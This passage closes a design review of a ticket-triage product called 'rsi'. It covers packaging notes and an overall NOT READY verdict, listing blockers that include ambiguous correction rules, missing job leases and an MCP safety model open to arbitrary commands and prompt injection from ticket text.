* D122: the pre-migration backup can be slow on a large database. Use the online backup API.
* Board drag (D55) does not say whether dragging to closed finalises the correction.
* D139 versus `tool_calls` truncated results: give the truncation size.

**Packaging**
* `uv tool install rsi` (D120): check that the name "rsi" is available on PyPI, or install from git.
* htmx must be vendored locally (CSP `'self'`), and `allowEval=false` must be set.
* The CI matrix (amd64 and arm64 with buildx/QEMU) is not described.

---

## Overall verdict: NOT READY

All five reviewers returned NOT READY.

The product depends on the learning loop. At present, the rules that turn ordinary edits, accepts and closes into corrections are ambiguous, and either reading biases the gate, most of all in auto mode (B1).

M1 also cannot start until three things exist:
* a statement of where team, prompt and config live once `rsi.app` becomes `rsi.core`, and what happens to existing data (B2);
* job leases and idempotency (B5);
* a DDL, route and file list (B6).

The agent milestone (M4) has two more blockers: a provider interface that cannot do tool use plus an API-key option the pinned boto3 lacks (B3), and an MCP safety model that allows arbitrary commands, secret redirection and ticket-text prompt injection (B4). Several reviewers recommend cutting M4 from v1 entirely (M2).

Fix B1, B2, B5 and B6 first, and settle the scope and order (M1, M2) at the same time. Draft 2 should shrink v1 to a smallest useful release: auth, tickets, suggest-mode triage with explicit accept and edit, improve, and Docker install.
